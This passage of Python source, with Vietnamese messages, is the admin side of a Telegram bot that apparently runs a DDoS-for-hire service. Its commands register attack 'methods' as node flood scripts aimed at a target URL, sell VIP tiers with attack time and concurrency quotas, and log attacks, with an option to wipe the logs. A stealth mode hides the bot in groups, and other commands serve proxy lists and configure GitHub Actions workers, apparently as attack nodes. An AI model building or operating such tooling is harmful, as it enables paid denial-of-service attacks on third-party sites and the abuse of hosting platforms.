
    if len(context.args) < 1:
        return await update.message.reply_text("⚠️ /dlproxies [tên_file.txt]", parse_mode='HTML')
    filename = context.args[0]
    if not filename.endswith('.txt'): filename += '.txt'
    if not os.path.exists(filename):
        return await update.message.reply_text(f"❌ <b>File {escape(filename)} không tồn tại!</b>", parse_mode='HTML')
    try:
        with open(filename, 'rb') as doc:
            await context.bot.send_document(
                chat_id=update.effective_chat.id, document=doc, filename=filename,
                caption=f"💾 <b>File:</b> {escape(filename)}", parse_mode='HTML'
            )
    except Exception as e:
        await update.message.reply_text(f"❌ <b>Lỗi:</b> {escape(str(e))}", parse_mode='HTML')


async def quan_ly_admin(update, context, action):
    if update.message.from_user.id not in ORIGINAL_ADMINS: return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    try: target_id = int(context.args[0])
    except: return await update.message.reply_text("⚠️ /addadmin [id]", parse_mode='HTML')

    if action == "add":
        db_query('INSERT OR IGNORE INTO admins (user_id) VALUES (?)', (target_id,))
        await update.message.reply_text(f"👑 <b>Đã cấp Admin cho ID:</b> {target_id}", parse_mode='HTML')
    else:
        db_query('DELETE FROM admins WHERE user_id=?', (target_id,))
        await update.message.reply_text(f"❌ <b>Đã gỡ Admin ID:</b> {target_id}", parse_mode='HTML')


async def quan_ly_chay_rieng(update, context, action):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    try: target_id = int(context.args[0])
    except: return await update.message.reply_text("⚠️ /allowprivate [id]", parse_mode='HTML')

    if action == "add":
        db_query('INSERT OR IGNORE INTO private_allowed (user_id) VALUES (?)', (target_id,))
        await update.message.reply_text(f"🔓 <b>Đã cấp Private cho ID:</b> {target_id}", parse_mode='HTML')
    else:
        db_query('DELETE FROM private_allowed WHERE user_id=?', (target_id,))
        await update.message.reply_text(f"🔒 <b>Đã thu hồi Private ID:</b> {target_id}", parse_mode='HTML')


async def xoa_lich_su_tan_cong(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    db_query('DELETE FROM attack_logs')
    await update.message.reply_text("🗑 <b>Đã xóa sạch lịch sử!</b>", parse_mode='HTML')


async def quan_ly_he_thong_com(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 2:
        curr_concurrent = get_system_setting("member_max_concurrent", "1")
        curr_max_time = get_system_setting("member_global_max_time", "60")
        curr_global = get_system_setting("global_max_concurrent", "2")
        curr_cooldown = get_system_setting("member_cooldown", "30")
        curr_quota = get_system_setting("member_daily_quota", "20")
        return await update.message.reply_text(
            "⚙️ <b>CẤU HÌNH HỆ THỐNG</b>\n\n"
            f"👤 Slot/user    : <b>{curr_concurrent}</b>\n"
            f"⏱ Max Time     : <b>{curr_max_time}s</b>\n"
            f"🌐 Slot toàn cục: <b>{curr_global}</b>\n"
            f"❄️ Cooldown     : <b>{curr_cooldown}s</b>\n\n"
            f"🎫 Quota member : <b>{curr_quota}</b>/ngày (0 = không giới hạn)\n\n"
            "📝 <b>Cú pháp:</b>\n"
            "<code>/setsystem [slot] [time] [global] [cd] [quota]</code>\n\n"
            "VD: <code>/setsystem 1 60 2 30 20</code>",
            parse_mode='HTML'
        )

    try:
        concurrent = int(context.args[0])
        max_time = int(context.args[1])
        global_slot = int(context.args[2]) if len(context.args) > 2 else None
        cooldown = int(context.args[3]) if len(context.args) > 3 else None
        member_quota = int(context.args[4]) if len(context.args) > 4 else None
    except ValueError:
        return await update.message.reply_text("⚠️ <b>Tham số phải là số!</b>", parse_mode='HTML')

    if concurrent < 1:
        return await update.message.reply_text("⚠️ <b>Slot/user phải ≥ 1!</b>", parse_mode='HTML')
    if max_time < 1:
        return await update.message.reply_text("⚠️ <b>Max Time phải ≥ 1!</b>", parse_mode='HTML')
    if member_quota is not None and member_quota < 0:
        return await update.message.reply_text("⚠️ <b>Quota phải ≥ 0!</b>", parse_mode='HTML')

    db_query('REPLACE INTO settings (key, value) VALUES ("member_max_concurrent", ?)', (str(concurrent),))
    db_query('REPLACE INTO settings (key, value) VALUES ("member_global_max_time", ?)', (str(max_time),))
    if global_slot is not None:
        db_query('REPLACE INTO settings (key, value) VALUES ("global_max_concurrent", ?)', (str(global_slot),))
    if cooldown is not None:
        db_query('REPLACE INTO settings (key, value) VALUES ("member_cooldown", ?)', (str(cooldown),))
    if member_quota is not None:
        db_query('REPLACE INTO settings (key, value) VALUES ("member_daily_quota", ?)', (str(member_quota),))

    result = (
        "✅ <b>CẬP NHẬT THÀNH CÔNG</b>\n\n"
        f"👤 Slot/user    : <b>{concurrent}</b>\n"
        f"⏱ Max Time     : <b>{max_time}s</b>"
    )
    if global_slot is not None:
        result += f"\n🌐 Slot toàn cục: <b>{global_slot}</b>"
    if cooldown is not None:
        result += f"\n❄️ Cooldown     : <b>{cooldown}s</b>"
    if member_quota is not None:
        result += f"\n🎫 Quota member : <b>{member_quota}</b>/ngày"

    await update.message.reply_text(result, parse_mode='HTML')


async def thiet_lap_goi_vip(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 6:
        return await update.message.reply_text(
            "⚠️ /setpackage [tên_gói] [time] [spam] [schedule] [cooldown] [slot] [quota/ngày]",
            parse_mode='HTML'
        )
    try:
        pkg_name = context.args[0].upper()
        m_time = int(context.args[1])
        spam, sch, cd, mc = int(context.args[2]), int(context.args[3]), int(context.args[4]), int(context.args[5])
        quota = int(context.args[6]) if len(context.args) > 6 else None
    except ValueError:
        return await update.message.reply_text("⚠️ <b>Tham số phải là số!</b>", parse_mode='HTML')

    if quota is None:
        old = db_query('SELECT quota FROM vip_packages WHERE package_name=?', (pkg_name,), fetch=True)
        quota = old[0][0] if old else 0
    if quota < 0:
        return await update.message.reply_text("⚠️ <b>Quota phải ≥ 0!</b>", parse_mode='HTML')

    db_query('REPLACE INTO vip_packages VALUES (?, ?, ?, ?, ?, ?, ?)', (pkg_name, m_time, quota, spam, sch, cd, mc))
    invalidate_vip_cache()

    await update.message.reply_text(
        f"✅ <b>Đã thiết lập gói {pkg_name}!</b>\n\n"
        f"⏱ Time    : <b>{m_time}s</b>\n"
        f"🔄 Spam    : {'✅' if spam else '❌'}\n"
        f"⏰ Schedule: {'✅' if sch else '❌'}\n"
        f"❄️ CD      : <b>{cd}s</b>\n"
        f"📶 Slot    : <b>{mc}</b>\n"
        f"🎫 Quota   : <b>{quota if quota > 0 else '♾'}</b>/ngày",
        parse_mode='HTML'
    )


async def vipuser_with_expiry(update, context, action):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if action == "add":
        if len(context.args) < 2:
            return await update.message.reply_text("⚠️ /vipuser [gói] [id] [ngày]", parse_mode='HTML')
        pkg_name = context.args[0].upper()
        try: uid = int(context.args[1])
        except ValueError:
            return await update.message.reply_text("⚠️ ID không hợp lệ!", parse_mode='HTML')

        days = 30
        if len(context.args) > 2:
            try: days = int(context.args[2])
            except ValueError: pass

        pkg_check = db_query('SELECT package_name FROM vip_packages WHERE package_name=?', (pkg_name,), fetch=True)
        if not pkg_check:
            return await update.message.reply_text(f"❌ Gói {pkg_name} không tồn tại!", parse_mode='HTML')

        expires = (datetime.now(timezone('Asia/Ho_Chi_Minh')) + timedelta(days=days)).strftime('%d-%m-%Y %H:%M')
        db_query('REPLACE INTO vip_users (user_id, package_name, expires_at) VALUES (?, ?, ?)', (uid, pkg_name, expires))
        db_query('DELETE FROM vip_reminders WHERE user_id=?', (uid,))
        invalidate_vip_cache(uid)

        await update.message.reply_text(
            f"👑 <b>Đã cấp {escape(pkg_name)} cho ID {uid}</b>\n"
            f"⏰ Hết hạn: <b>{expires}</b> ({days} ngày)",
            parse_mode='HTML'
        )
        try:
            await context.bot.send_message(
                chat_id=uid,
                text=(
                    "🎉 <b>VIP đã được kích hoạt / gia hạn</b>\n\n"
                    f"📦 Gói: <b>{escape(pkg_name)}</b>\n"
                    f"⏰ Hết hạn: <b>{expires}</b>\n"
                    f"⏳ {_vip_remaining_text(expires)}"
                ),
                parse_mode='HTML'
            )
        except Exception:
            pass
    else:
        try: uid = int(context.args[0])
        except ValueError:
            return await update.message.reply_text("⚠️ ID không hợp lệ!", parse_mode='HTML')
        db_query('DELETE FROM vip_users WHERE user_id=?', (uid,))
        db_query('DELETE FROM vip_reminders WHERE user_id=?', (uid,))
        invalidate_vip_cache(uid)
        await update.message.reply_text(f"❌ Đã hủy VIP của ID: {uid}", parse_mode='HTML')


async def sua_rieng_vip_user(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 3:
        return await update.message.reply_text("⚠️ /editvip [id] [time/cooldown/concurrent/quota] [giá_trị]", parse_mode='HTML')
    try:
        uid = int(context.args[0])
        field = context.args[1].lower()
        val = int(context.args[2])
    except ValueError:
        return await update.message.reply_text("⚠️ <b>Thông số phải là số!</b>", parse_mode='HTML')

    if not check_vip_status(uid):
        return await update.message.reply_text("❌ <b>ID này không phải VIP!</b>", parse_mode='HTML')

    if field == "time": db_query('UPDATE vip_users SET custom_max_time = ? WHERE user_id = ?', (val, uid))
    elif field == "cooldown": db_query('UPDATE vip_users SET custom_cooldown = ? WHERE user_id = ?', (val, uid))
    elif field == "concurrent": db_query('UPDATE vip_users SET custom_max_concurrent = ? WHERE user_id = ?', (val, uid))
    elif field == "quota": db_query('UPDATE vip_users SET custom_quota = ? WHERE user_id = ?', (val, uid))
    else: return await update.message.reply_text("❌ <b>Chỉ dùng: time / cooldown / concurrent / quota</b>", parse_mode='HTML')

    invalidate_vip_cache(uid)
    await update.message.reply_text(f"✅ <b>Đã đổi {field} của ID {uid} thành {val}!</b>", parse_mode='HTML')


async def stop_process(update, context):
    user = update.effective_user
    if not user:
        return

    if update.callback_query:
        try:
            msg = update.callback_query.message
        except Exception:
            return
        chat_id = msg.chat.id
        chat_type = msg.chat.type
        reply_func = msg.reply_text
    elif update.message:
        chat_id = update.message.chat.id
        chat_type = update.message.chat.type
        reply_func = update.message.reply_text
    else:
        return

    is_private = (chat_type == 'private')

    if not is_admin(user.id):
        if is_private or update.callback_query:
            try:
                await reply_func("🚫 <b>Chỉ Admin mới dùng được lệnh này!</b>", parse_mode='HTML')
            except Exception:
                pass
        return

    if get_stealth_mode() and not is_private and not update.callback_query:
        return

    if update.callback_query:
        try:
            await update.callback_query.answer("⏹ Đang dừng khẩn cấp...")
        except Exception as e:
            logger.warning(f"Callback answer fail: {e}")

    cancelled_scheduled = 0
    cancelled_looping = 0

    try:
        active_users.clear()
        attack_queue.clear()
        for jid, job in list(remote_pending_jobs.items()):
            remote_pending_jobs.pop(jid, None)
            await _finish_remote_job(job, 'cancelled')
        for jid, job in list(remote_running_jobs.items()):
            job['cancelled'] = True
        for tasks in list(user_attack_tasks.values()):
            for task in list(tasks):
                try:
                    task.cancel()
                except Exception:
                    pass
        user_attack_tasks.clear()

        for t_id, t_info in list(scheduled_tasks.items()):
            try:
                t_info['task'].cancel()
                cancelled_scheduled += 1
            except Exception:
                pass
        scheduled_tasks.clear()

        for u_id, sp_info in list(looping_tasks.items()):
            try:
                sp_info['task'].cancel()
                cancelled_looping += 1
            except Exception:
                pass
        looping_tasks.clear()

        paused_tasks.clear()

        try:
            proc = await asyncio.create_subprocess_shell(
                "pkill -9 -f 'max-old-space-size=65536'",
                stdout=asyncio.subprocess.DEVNULL,
                stderr=asyncio.subprocess.DEVNULL
            )
            await proc.wait()
        except Exception as e:
            logger.warning(f"pkill shell error: {e}")

        db_query('DELETE FROM scheduled_jobs')

    except Exception as e:
        logger.error(f"pkill error: {e}")

    text = (
        "⏹ <b>DỪNG KHẨN CẤP</b>\n\n"
        "✅ <b>Đã dọn dẹp toàn bộ!</b>\n\n"
        f"🧹 Scheduled tasks: <b>{cancelled_scheduled} hủy</b>\n"
        f"🧹 Looping tasks  : <b>{cancelled_looping} hủy</b>\n"
        f"🧹 Node processes : <b>Killed</b>\n"
        f"🧹 Active counter : <b>Cleared</b>\n\n"
        f"🕒 <code>{get_thoi_gian_vn()}</code>"
    )

    try:
        await reply_func(text, parse_mode='HTML')
    except Exception as e:
        logger.error(f"Reply error: {e}")


async def bot_on(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    set_bot_state(True)
    await update.message.reply_text("✅ <b>Hệ thống ONLINE.</b>", parse_mode='HTML')


async def bot_off(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    set_bot_state(False)
    await update.message.reply_text("❌ <b>Hệ thống OFFLINE.</b>", parse_mode='HTML')


async def them_phuong_thuc(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 3:
        return await update.message.reply_text(
            "⚠️ <b>Cú pháp:</b>\n"
            "<code>/add [name] [GET/POST/NONE] [url] [args...]</code>\n\n"
            "🔖 <b>Cờ đặc biệt:</b>\n"
            "▸ <code>[vip]</code> — VIP only\n"
            "▸ <code>[member]</code> — Member (mặc định)\n"
            "▸ <code>timeset N</code> — Thời gian mặc định N giây\n"
            "  <i>(số N cũng được truyền vào script)</i>\n"
            "▸ <code>max=N</code> — Max time N giây (0 = không giới hạn)\n"
            "▸ <code>group=HTTP</code> — Nhóm method\n"
            "▸ <code>desc=Mô_tả_ngắn</code> — Mô tả (dùng _ thay khoảng trắng)",
            parse_mode='HTML'
        )

    method_name = context.args[0]
    req_method = context.args[1].upper()
    url = context.args[2]
    attack_time = 60
    description = ''
    category = 'Chung'
    max_time = None

    if req_method not in ['GET', 'POST', 'NONE']:
        return await update.message.reply_text("⚠️ <b>Loại phải là GET, POST hoặc NONE.</b>", parse_mode='HTML')

    for arg in context.args[3:]:
        if arg.startswith('desc='):
            description = arg[5:].replace('_', ' ').strip()
        elif arg.startswith('group='):
            category = arg[6:].replace('_', ' ').strip() or 'Chung'
        elif arg.startswith('max='):
            try:
                max_time = int(arg[4:])
            except ValueError:
                return await update.message.reply_text("⚠️ <b>max phải là số!</b>", parse_mode='HTML')
            if max_time < 0:
                return await update.message.reply_text("⚠️ <b>max phải ≥ 0!</b>", parse_mode='HTML')

    if 'timeset' in context.args:
        try:
            idx = context.args.index('timeset')
            attack_time = int(context.args[idx + 1])
        except (ValueError, IndexError):
            return await update.message.reply_text(
                "🔥 <b>Sai cú pháp timeset!</b>\n"
                "Đúng: <code>timeset 120</code>",
                parse_mode='HTML'
            )

    if max_time is None:
        max_time = attack_time
    elif max_time > 0 and attack_time > max_time:
        attack_time = max_time

    visibility = 'VIP' if '[vip]' in context.args else 'MEMBER'
    extra_args = [
        arg for arg in context.args[3:]
        if arg not in ['[vip]', '[member]', 'timeset']
        and not arg.startswith(('desc=', 'group=', 'max='))
    ]

    if req_method == 'NONE':
        cmd = f"node --max-old-space-size=65536 {method_name} {url} " + " ".join(extra_args)
    else:
        cmd = f"node --max-old-space-size=65536 {method_name} {req_method} {url} " + " ".join(extra_args)

    cmd = cmd.strip()

    db_query(
        '''REPLACE INTO methods
        (name, type, url, time, visibility, command, enabled, description, category, max_time)
        VALUES (?, ?, ?, ?, ?, ?, 1, ?, ?, ?)''',
        (method_name, req_method, url, attack_time, visibility, cmd, description, category, max_time)
    )
    invalidate_methods_cache()

    await update.message.reply_text(
        f"✅ <b>Đã thêm method thành công!</b>\n\n"
        f"📝 Name      : <code>{method_name}</code>\n"
        f"🔧 Type      : <b>{req_method}</b>\n"
        f"🎯 URL mẫu   : <code>{escape(url)}</code>\n"
        f"🗂 Nhóm      : <b>{escape(category)}</b>\n"
        f"📝 Mô tả     : <i>{escape(description) if description else '(chưa có)'}</i>\n"
        f"⏱ Time      : <b>{attack_time}s</b> · max <b>{max_time if max_time > 0 else '♾'}</b>\n"
        f"👑 Visibility: <b>{visibility}</b>\n"
        f"📦 Args      : <code>{' '.join(extra_args) if extra_args else '(none)'}</code>\n\n"
        f"⚙️ <b>Command:</b>\n<code>{escape(cmd)}</code>",
        parse_mode='HTML'
    )


async def sua_phuong_thuc(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 3:
        return await update.message.reply_text(
            "⚠️ <b>Cú pháp:</b> <code>/editmethod [name] [field] [value]</code>\n\n"
            "▸ <code>desc</code> — mô tả\n"
            "▸ <code>group</code> — nhóm (HTTP, Layer7...)\n"
            "▸ <code>max</code> — max time (0 = không giới hạn)\n"
            "▸ <code>time</code> — thời gian mặc định\n"
            "▸ <code>visibility</code> — VIP / MEMBER\n"
            "▸ <code>enabled</code> — on / off\n\n"
            "VD: <code>/editmethod httpflood group HTTP</code>",
            parse_mode='HTML'
        )

    method_name = context.args[0]
    field = context.args[1].lower()
    value = ' '.join(context.args[2:]).strip()

    exists = db_query('SELECT name FROM methods WHERE name=?', (method_name,), fetch=True)
    if not exists:
        return await update.message.reply_text("❌ <b>Method không tồn tại!</b>", parse_mode='HTML')

    if field in ('desc', 'description'):
        db_query('UPDATE methods SET description=? WHERE name=?', (value, method_name))
    elif field in ('group', 'category'):
        db_query('UPDATE methods SET category=? WHERE name=?', (value or 'Chung', method_name))
    elif field in ('max', 'max_time'):
        try:
            val = int(value)
        except ValueError:
            return await update.message.reply_text("⚠️ <b>max phải là số!</b>", parse_mode='HTML')
        if val < 0:
            return await update.message.reply_text("⚠️ <b>max phải ≥ 0!</b>", parse_mode='HTML')
        db_query('UPDATE methods SET max_time=? WHERE name=?', (val, method_name))
    elif field == 'time':
        try:
            val = int(value)
        except ValueError:
            return await update.message.reply_text("⚠️ <b>time phải là số!</b>", parse_mode='HTML')
        if val < 1:
            return await update.message.reply_text("⚠️ <b>time phải ≥ 1!</b>", parse_mode='HTML')
        db_query('UPDATE methods SET time=? WHERE name=?', (val, method_name))
    elif field in ('visibility', 'vip'):
        val = value.upper()
        if val not in ('VIP', 'MEMBER'):
            return await update.message.reply_text("⚠️ <b>visibility phải là VIP hoặc MEMBER!</b>", parse_mode='HTML')
        db_query('UPDATE methods SET visibility=? WHERE name=?', (val, method_name))
    elif field in ('enabled', 'status'):
        val = value.lower()
        if val in ('1', 'on', 'true', 'yes', 'bật'):
            enabled = 1
        elif val in ('0', 'off', 'false', 'no', 'tắt'):
            enabled = 0
        else:
            return await update.message.reply_text("⚠️ <b>enabled phải là on hoặc off!</b>", parse_mode='HTML')
        db_query('UPDATE methods SET enabled=? WHERE name=?', (enabled, method_name))
    else:
        return await update.message.reply_text(
            "❌ <b>Chỉ dùng: desc / group / max / time / visibility / enabled</b>",
            parse_mode='HTML'
        )

    invalidate_methods_cache()
    await update.message.reply_text(
        f"✅ <b>Đã cập nhật {escape(field)} của method</b> <code>{escape(method_name)}</code>",
        parse_mode='HTML'
    )


async def bat_tat_phuong_thuc(update, context, force=None):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 1:
        return await update.message.reply_text("⚠️ /toggle [name]", parse_mode='HTML')

    method_name = context.args[0]
    row = db_query('SELECT enabled FROM methods WHERE name=?', (method_name,), fetch=True)
    if not row:
        return await update.message.reply_text("❌ <b>Method không tồn tại!</b>", parse_mode='HTML')

    current = 1 if row[0][0] is None else int(row[0][0])
    new_state = current ^ 1 if force is None else int(force)
    db_query('UPDATE methods SET enabled=? WHERE name=?', (new_state, method_name))
    invalidate_methods_cache()
    await update.message.reply_text(
        f"{'🟢 Đã bật' if new_state else '🔴 Đã tắt'} method <b>{escape(method_name)}</b>",
        parse_mode='HTML'
    )


async def xoa_phuong_thuc(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    db_query('DELETE FROM methods WHERE name=?', (context.args[0],))
    invalidate_methods_cache()
    await update.message.reply_text(f"✅ <b>Đã xóa method:</b> {context.args[0]}", parse_mode='HTML')


async def them_nhom(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    try: gid = int(context.args[0])
    except: return await update.message.reply_text("⚠️ ID không hợp lệ.", parse_mode='HTML')
    db_query('INSERT OR IGNORE INTO groups_allowed (group_id) VALUES (?)', (gid,))
    await update.message.reply_text(f"✅ <b>Đã cấp phép nhóm:</b> {gid}", parse_mode='HTML')


async def xoa_nhom(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    try: gid = int(context.args[0])
    except: return await update.message.reply_text("⚠️ ID không hợp lệ.", parse_mode='HTML')
    db_query('DELETE FROM groups_allowed WHERE group_id=?', (gid,))
    await update.message.reply_text(f"❌ <b>Đã hủy phép nhóm:</b> {gid}", parse_mode='HTML')


async def quan_ly_blacklist(update, context, action):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    domain = context.args[0].lower()
    if action == "add":
        db_query('INSERT OR IGNORE INTO blacklist (domain) VALUES (?)', (domain,))
        await update.message.reply_text(
            f"✅ <b>Đã thêm vào Blacklist:</b> <code>{domain}</code>\n\n"
            f"💡 <i>Exact: chỉ chặn đúng domain</i>\n"
            f"💡 <i>Wildcard (*.edu.vn): chặn domain + subdomain</i>",
            parse_mode='HTML'
        )
    else:
        db_query('DELETE FROM blacklist WHERE domain=?', (domain,))
        await update.message.reply_text(f"✅ <b>Đã gỡ:</b> <code>{domain}</code>", parse_mode='HTML')


async def ban_user(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 2:
        return await update.message.reply_text(
            "⚠️ <b>Cú pháp:</b> <code>/ban [user_id] [số_ngày] [lý do]</code>\n"
            "▸ <code>0</code> ngày = ban vĩnh viễn\n"
            "VD: <code>/ban 123456 7 spam lệnh</code>",
            parse_mode='HTML'
        )

    try:
        uid = int(context.args[0])
        days = int(context.args[1])
    except ValueError:
        return await update.message.reply_text("⚠️ <b>ID và số ngày phải là số!</b>", parse_mode='HTML')
    if is_admin(uid):
        return await update.message.reply_text("⚠️ <b>Không thể ban Admin!</b>", parse_mode='HTML')
    if days < 0:
        return await update.message.reply_text("⚠️ <b>Số ngày phải ≥ 0!</b>", parse_mode='HTML')

    reason = ' '.join(context.args[2:]).strip()[:300] or 'Không có lý do'
    expires_at = None
    if days > 0:
        expires_at = (
            datetime.now(timezone('Asia/Ho_Chi_Minh')) + timedelta(days=days)
        ).strftime('%d-%m-%Y %H:%M')

    db_query(
        'INSERT OR REPLACE INTO banned_users (user_id, reason, banned_at, expires_at, banned_by) '
        'VALUES (?, ?, ?, ?, ?)',
        (uid, reason, get_thoi_gian_vn(), expires_at, update.message.from_user.id)
    )
    stopped = _stop_user_tasks(uid)
    stopped['remote'] = await _stop_user_remote_jobs(uid)
    await update.message.reply_text(
        f"🚫 <b>Đã ban ID</b> <code>{uid}</code>\n"
        f"📝 Lý do: <b>{escape(reason)}</b>\n"
        f"⏰ Hết hạn: <b>{expires_at or 'Vĩnh viễn'}</b>\n"
        f"🧹 Đã dừng task: <b>{sum(stopped.values())}</b>",
        parse_mode='HTML'
    )
    try:
        await context.bot.send_message(
            chat_id=uid, text=_ban_text({'reason': reason, 'expires_at': expires_at}),
            parse_mode='HTML'
        )
    except Exception:
        pass


async def unban_user(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if len(context.args) < 1:
        return await update.message.reply_text("⚠️ <b>Cú pháp:</b> /unban [user_id]", parse_mode='HTML')
    try:
        uid = int(context.args[0])
    except ValueError:
        return await update.message.reply_text("⚠️ <b>ID không hợp lệ!</b>", parse_mode='HTML')
    db_query('DELETE FROM banned_users WHERE user_id=?', (uid,))
    await update.message.reply_text(f"✅ <b>Đã bỏ ban ID</b> <code>{uid}</code>", parse_mode='HTML')


async def ban_list(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    rows = db_query(
        'SELECT user_id, reason, expires_at FROM banned_users ORDER BY user_id',
        fetch=True
    ) or []
    lines = ["🚫 <b>Danh sách ban</b>", ""]
    count = 0
    for uid, reason, expires_at in rows:
        if not get_active_ban(uid):
            continue
        count += 1
        lines.append(
            f"• <code>{uid}</code> — {escape(str(reason or 'Không có lý do'))}\n"
            f"  ⏰ {escape(str(expires_at)) if expires_at else 'Vĩnh viễn'}"
        )
    if count == 0:
        lines.append("<i>Không có user nào đang bị ban.</i>")
    await update.message.reply_text("\n".join(lines), parse_mode='HTML')


async def chu_dong_backup_db(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return
    await update.message.reply_text("📦 <b>Đang đóng gói...</b>", parse_mode='HTML')
    await tele_backup_db(context)


async def upload_db(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    if update.message.document:
        if update.message.document.file_name == DB_FILE:
            file = await update.message.document.get_file()
            await file.download_to_drive(custom_path=DB_FILE)
            await update.message.reply_text("✅ <b>Đã nhận DB mới!</b>", parse_mode='HTML')
        else:
            await update.message.reply_text(f"❌ <b>Sai tên! Phải là {DB_FILE}</b>", parse_mode='HTML')
    else:
        await update.message.reply_text(f"⚠️ <b>Đính kèm file {DB_FILE}</b>", parse_mode='HTML')


async def pause_task(update, context):
    if not is_admin(update.message.from_user.id): return
    if len(context.args) < 1:
        return await update.message.reply_text("⚠️ /pause [task_id]", parse_mode='HTML')
    tid = context.args[0].upper()
    if tid in scheduled_tasks:
        scheduled_tasks[tid]['task'].cancel()
        paused_tasks[tid] = scheduled_tasks.pop(tid)
        await update.message.reply_text(f"⏸ <b>Đã tạm dừng {tid}</b>", parse_mode='HTML')
    else:
        await update.message.reply_text("❌ Không tìm thấy task!", parse_mode='HTML')


async def resume_task(update, context):
    if not is_admin(update.message.from_user.id): return
    if len(context.args) < 1:
        return await update.message.reply_text("⚠️ /resume [task_id]", parse_mode='HTML')
    tid = context.args[0].upper()
    if tid in paused_tasks:
        await update.message.reply_text(f"▶️ Cần đặt lại lịch cho {tid}", parse_mode='HTML')
        del paused_tasks[tid]
    else:
        await update.message.reply_text("❌ Không tìm thấy!", parse_mode='HTML')


async def export_logs(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    days = 7
    if context.args:
        try: days = int(context.args[0])
        except ValueError: pass

    rows = db_query('SELECT user_id, username, target, method, duration, time_at FROM attack_logs ORDER BY id DESC', fetch=True)
    if not rows:
        return await update.message.reply_text("📭 Không có logs!", parse_mode='HTML')

    output = io.StringIO()
    writer = csv.writer(output)
    writer.writerow(['user_id', 'username', 'target', 'method', 'duration', 'time_at'])
    for r in rows:
        writer.writerow(r)

    bio = io.BytesIO(output.getvalue().encode('utf-8-sig'))
    await context.bot.send_document(
        chat_id=update.effective_chat.id, document=bio,
        filename=f'attack_logs_{days}d.csv',
        caption=f"📊 <b>Export {len(rows)} logs</b>", parse_mode='HTML'
    )


async def help_admin(update, context):
    if not is_admin(update.message.from_user.id): return
    is_private = update.message.chat.type == 'private'
    if get_stealth_mode() and not is_private: return

    msg = (
        "⚡ <b>Bảng điều khiển Admin</b>\n\n"
        "🔧 <b>HỆ THỐNG</b>\n"
        "▸ /on | /off — Bật/tắt bot\n"
        "▸ /botro — Chế độ ẩn\n"
        "▸ /pkill — Dừng khẩn cấp\n"
        "▸ /vps — Server stats\n"
        "▸ /sysstats — Stats chi tiết\n"
        "▸ /backup | /upload — DB\n"
        "▸ /exportlogs — Xuất CSV\n"
        "▸ /setbackup | /backups — Auto backup\n"
        "▸ /status — Trạng thái hệ thống\n"
        "▸ /workers — Worker GitHub Actions\n"
        "▸ /setworkermode | /setworkertoken — Cấu hình worker\n\n"
        "🔒 <b>PHÂN QUYỀN</b>\n"
        "▸ /addadmin | /deladmin\n"
        "▸ /allowprivate | /delprivate\n"
        "▸ /addgroup | /delgroup\n"
        "▸ /addblacklist | /delblacklist\n\n"
        "▸ /ban | /unban | /banlist — Quản lý ban user\n"
        "🧬 <b>METHOD & LOGS</b>\n"
        "▸ /add | /del — Method\n"
        "▸ /editmethod — Mô tả, nhóm, max time\n"
        "▸ /toggle | /enable | /disable — Bật/tắt method\n"
        "▸ /logs | /clearlogs — Attack\n\n"
        "👑 <b>VIP MANAGEMENT</b>\n"
        "▸ /setpackage — Tạo gói VIP (quota tùy chọn)\n"
        "▸ /vipuser [gói] [id] [ngày]\n"
        "▸ /delvip — Hủy VIP\n"
        "▸ /editvip — Sửa quyền (có quota)\n\n"
        "⚙️ <b>CẤU HÌNH</b>\n"
        "▸ /setsystem [slot] [time] [global] [cd] [quota]\n\n"
        "▸ /setreferral — Cấu hình thưởng referral\n\n"
        "💼 <b>KHÁC</b>\n"
        "▸ /replyticket — Trả lời ticket\n"
        "▸ /stop — User tự dừng task của mình\n"
        "▸ /referral — Link giới thiệu của user\n"
        "▸ /pause /resume — Task control"
    )
    await update.message.reply_text(msg, parse_mode='HTML')


def make_handler(func, min_args, help_text, *extra_args):
    async def wrapper(update, context):
        if len(context.args) < min_args:
